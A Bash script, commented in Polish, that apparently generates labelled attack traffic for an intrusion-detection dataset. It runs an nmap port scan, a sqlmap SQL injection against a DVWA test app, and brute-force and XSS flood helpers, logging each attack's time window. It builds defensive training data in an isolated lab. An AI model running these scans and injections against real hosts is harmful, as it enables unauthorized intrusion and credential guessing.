#!/usr/bin/env bash
#
# Kontener attacker (Kali) - pierwsza wersja generowania danych (archiwalna, zawężony zakres).
#
# Generujemy tylko klasy rzadkie / webowe (uzupełnienie CIC-IDS2017):
#   - Web Attack - Sql Injection   (sqlmap na DVWA)
#   - Web Attack - XSS             (xss_flood.sh - payloady na DVWA)
#   - Web Attack - Brute Force     (brute_flood.sh - curl na modul brute DVWA)
#   - PortScan                     (opcjonalnie, nmap - szybki rekonesans)
#
# Klasy liczne w CIC-IDS2017 (DoS/DDoS/Patator) pomijamy - mamy ich dość.
#
# Każdy atak zapisuje okno czasowe (start/koniec/etykieta) do JSONL,
# używane potem do etykietowania przepływów (label_flows.py).
#
# Użycie:
#   bash run_attacks.sh <IP_OFIARY> [plik_logu]
# Przykład:
#   bash run_attacks.sh 10.0.0.20
#
# Uruchamiać tylko w izolowanym laboratorium, przeciw własnej maszynie-ofierze.
#
# Brute force idzie przez własny generator na curl (brute_flood.sh), nie przez hydrę:
# /login.php ma token CSRF, więc hydra fałszywie wykrywa sukces, a dwukropek w nagłówku
# Cookie psuje jej parser http-get-form. sqlmap dostaje --flush-session/--fresh-queries,
# bo inaczej przy powtórnym uruchomieniu wznawia sesję z dysku i nie wysyła żądań.
set -uo pipefail

TARGET="${1:?Podaj IP ofiary, np. 10.0.0.20}"
LOG="${2:-data/captures/attack_log.jsonl}"
WORDLIST="${WORDLIST:-/usr/share/wordlists/rockyou.txt}"
DVWA_COOKIE="${DVWA_COOKIE:-security=low; PHPSESSID=CHANGEME}"
RUN_PORTSCAN="${RUN_PORTSCAN:-1}"

mkdir -p "$(dirname "$LOG")"

run_attack() {
  local label="$1"; shift
  local start end
  start="$(date --iso-8601=seconds)"
  echo "[*] $(date +%T) START: $label"
  "$@" >/dev/null 2>&1
  end="$(date --iso-8601=seconds)"
  printf '{"start":"%s","end":"%s","label":"%s","target":"%s"}\n' \
    "$start" "$end" "$label" "$TARGET" >> "$LOG"
  echo "[*] $(date +%T) KONIEC: $label"
  sleep 5
}

echo "=== Generacja danych (web): cel=$TARGET, log=$LOG ==="

if [[ "$RUN_PORTSCAN" == "1" ]]; then
  run_attack "PortScan" \
    nmap -sS -p1-10000 -T4 "$TARGET"
fi

run_attack "Web Attack - Brute Force" \
  bash "$(dirname "$0")/brute_flood.sh" "$TARGET" "$DVWA_COOKIE" "$WORDLIST"

run_attack "Web Attack - Sql Injection" \
  sqlmap -u "http://$TARGET/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="$DVWA_COOKIE" --batch --level=3 --risk=2 \
  --flush-session --fresh-queries

run_attack "Web Attack - XSS" \
  bash "$(dirname "$0")/xss_flood.sh" "$TARGET" "$DVWA_COOKIE"

echo "=== Zakonczono. Okna czasowe w: $LOG ==="
echo "Dalej: konwersja kontenerem cicflowmeter (patrz docker/README.md), potem src.capture.label_flows"
